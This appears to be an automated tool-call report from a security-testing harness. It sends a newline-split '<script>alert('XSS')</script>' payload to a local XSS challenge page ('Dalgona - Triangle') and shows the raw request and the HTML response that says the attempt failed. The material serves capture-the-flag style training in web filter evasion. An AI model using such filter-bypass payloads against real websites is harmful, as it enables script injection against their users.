# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: test_newline_in_script
- **Call ID**: 3Klb6eClI1JmihlzkJ7aA82BBpy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: |-
    name=<scr
    ipt>alert('XSS')</scr
    ipt>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (233 bytes):
GET /page?name=%3Cscr%0Aipt%3Ealert%28%27XSS%27%29%3C%2Fscr%0Aipt%3E HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 641ns, connect: 1.012727ms, server: 183.974308ms, total: 186.138777ms
[info] response: HTTP/1.0 200 OK (body size: 926)
[info] response packet [size:1081] saved to /home/djx/yakit-projects/temp/http-response-1808124985.txt
[info] response packet (1081 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:15:27 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<scr
ipt>alert()</scr
ipt>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
